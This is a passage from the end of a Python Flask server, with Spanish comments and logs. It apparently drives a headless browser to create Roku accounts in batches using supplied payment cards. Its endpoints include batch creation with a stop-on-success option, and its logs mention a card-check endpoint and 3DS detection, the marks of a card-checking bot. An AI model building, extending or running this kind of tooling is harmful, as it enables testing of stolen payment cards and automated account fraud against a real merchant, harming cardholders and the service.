    def _run():
        try:
            with sync_playwright() as p:
                browser = p.chromium.launch(headless=HEADLESS, args=['--no-sandbox'])
                page = browser.new_page()
                page.goto(ROKU_SIGNUP_URL, wait_until='domcontentloaded', timeout=30000)
                logger.info("✅ Navegador abierto. Cerrando en 15s...")
                time.sleep(15)
                browser.close()
        except Exception as e:
            logger.error(f"Error: {e}")
    threading.Thread(target=_run, daemon=True).start()
    return jsonify({'success': True, 'message': 'Test iniciado'})


@app.route('/api/create-single', methods=['POST'])
def create_single():
    if checking_status['active']:
        return jsonify({'success': False, 'message': 'Lote en progreso'}), 400
    data = request.json or {}
    cards = data.get('cards')  # opcional: lista de cartas
    checker = RokuSignupChecker(headless=HEADLESS)
    return jsonify(checker.create_account(cards))


@app.route('/api/create-batch', methods=['POST'])
def create_batch():
    global checking_status
    if checking_status['active']:
        return jsonify({'error': 'Lote en progreso'}), 400
    data = request.json or {}
    quantity = int(data.get('quantity', 1))
    stop_on_success = bool(data.get('stop_on_success', False))
    if quantity < 1:
        return jsonify({'error': 'Cantidad >= 1'}), 400
    checking_status = {
        'active': True, 'processed': 0, 'success': 0, 'error': 0,
        'current': '', 'results': [], 'thread': None,
        'stop_on_success': stop_on_success
    }
    thread = threading.Thread(target=process_batch_worker, args=(quantity, stop_on_success))
    thread.daemon = True
    thread.start()
    checking_status['thread'] = thread
    return jsonify({'success': True, 'quantity': quantity})


@app.route('/api/results', methods=['GET'])
def get_results():
    return jsonify({
        'results': checking_status['results'][-100:],
        'stats': {
            'total': len(checking_status['results']),
            'success': checking_status['success'],
            'error': checking_status['error']
        }
    })


@app.route('/api/cancel', methods=['POST'])
def cancel_batch():
    global checking_status
    checking_status['active'] = False
    return jsonify({'success': True})


if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    debug = os.environ.get('FLASK_ENV', 'production') == 'development'
    logger.info(f"🚀 Servidor v2.9 en puerto {port} | Headless: {HEADLESS}")
    logger.info(f"🆕 /api/check-card: recibe tarjeta del frontend")
    logger.info(f"🛡️ 3DS detection incluida | 📸 Screenshot base64")
    app.run(host='0.0.0.0', port=port, debug=debug)